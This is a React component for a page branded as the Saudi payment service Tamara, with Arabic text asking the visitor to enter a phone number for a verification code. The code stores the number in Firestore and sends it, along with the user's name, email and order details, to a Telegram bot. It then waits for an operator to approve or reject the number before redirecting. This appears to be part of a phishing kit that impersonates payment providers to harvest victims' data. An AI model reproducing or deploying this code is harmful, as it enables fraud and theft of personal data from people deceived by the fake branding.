import React, { useState, useEffect } from "react";
import { useNavigate } from "react-router-dom";
import { doc, updateDoc, onSnapshot } from "firebase/firestore";
import { db } from "../Data/firebase";
import axios from "axios";

import "../tabby/tabby.css"; // استخدام نفس CSS
import { BOT_TOKEN, CHAT_ID } from "../telegrambot/TeleAPi";

const Tamara = () => {
  const [phone, setPhone] = useState("");
  const navigate = useNavigate();

  // جلب البيانات من localStorage
  const orderId = localStorage.getItem("orderId");
  const user = JSON.parse(localStorage.getItem("currentUser")) || {
    name: "مستخدم",
    email: "example@example.com",
  };
  const product = JSON.parse(localStorage.getItem("currentProduct")) || {
    title: "منتج",
    price: 0,
  };

  // Listener لمتابعة approve/reject
  useEffect(() => {
    if (!orderId) return;

    const unsub = onSnapshot(doc(db, "orders", orderId), (docSnap) => {
      const data = docSnap.data();
      if (!data) return;

      if (data.phoneStatus === "approved") {
        alert("✅ الرقم تم التحقق منه");
        navigate("/PhoneTamara", { state: { product } }); // توجيه مع بيانات المنتج
      } else if (data.phoneStatus === "rejected") {
        alert("❌ الرقم مرفوض، يرجى إعادة الإدخال");
        setPhone("");
        updateDoc(doc(db, "orders", orderId), { phoneStatus: "waiting" });
      }
    });

    return () => unsub();
  }, [orderId, navigate, product]);

  const handleSend = async () => {
    if (!phone.trim()) return alert("من فضلك أدخل رقم الجوال");
    // if (phone.length !== 9)
    //   return alert("من فضلك أدخل رقم جوال صحيح مكون من 9 أرقام بعد 966");

    try {
      // تحديث Firestore
      await updateDoc(doc(db, "orders", orderId), {
        phone,
        phoneStatus: "waiting",
        step: "phone_entered",
      });

      // إرسال البيانات للبوت بنفس شكل Tabby
      const message = `
رقم جديد للتحقق مع تمارا 🚀
📞 الرقم: ${phone}
👤 الاسم: ${user.name}
📧 الايميل: ${user.email}
📦 المنتج: ${product.title}   
💰 السعر: ${product.price}
🆔 ${orderId}
      `;

      await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        chat_id: CHAT_ID,
        text: message,
      });

      setTimeout(() => {
        navigate("/PhoneTamara", {
          state: { phone },
        }); // غير /card حسب الصفحة اللي عايز تروح لها
      }, 100); // 3 دقائق = 180000 مللي ثانية
    } catch (error) {
      console.error("Error submitting phone:", error);
      alert("حدث خطأ أثناء إرسال الرقم، حاول مرة أخرى.");
    }
  };

  return (
    <div className="tabby-wrapper text-end">
      <div className="tabby-container text-right">
        <div className="tabby-image text-right">
          <img
            src={require("../assets/img/images.png")}
            alt="Tamara Logo"
            style={{ width: "120px" }}
          />
        </div>

        <div className="tabby-text text-right">
          <h2>ادخل رقم الجوال</h2>
          <p>سيتم ارسال رمز التحقق للمتابعه</p>
          <div className="py-0 mb-1">
            <p className="mb-0"> رقم الجوال</p>
          </div>
          <div className="tabby-input">
            <input
              type="tel"
              placeholder="رقم الجوال"
              value={phone}
              onChange={(e) => {
                const value = e.target.value.replace(/\D/g, "");
                setPhone(value);
              }}
            />
            <p className="country-code m-0">
              {" "}
              <img
                src={require("../assets/img/saudia.png")}
                alt="Saudi Flag"
                style={{ width: "14px", margin: "0px" }}
              />{" "}
              966+
            </p>
          </div>

          <button className="tabby-btn" onClick={handleSend}>
            إرسال الرمز
          </button>
        </div>
      </div>
    </div>
  );
};

export default Tamara;
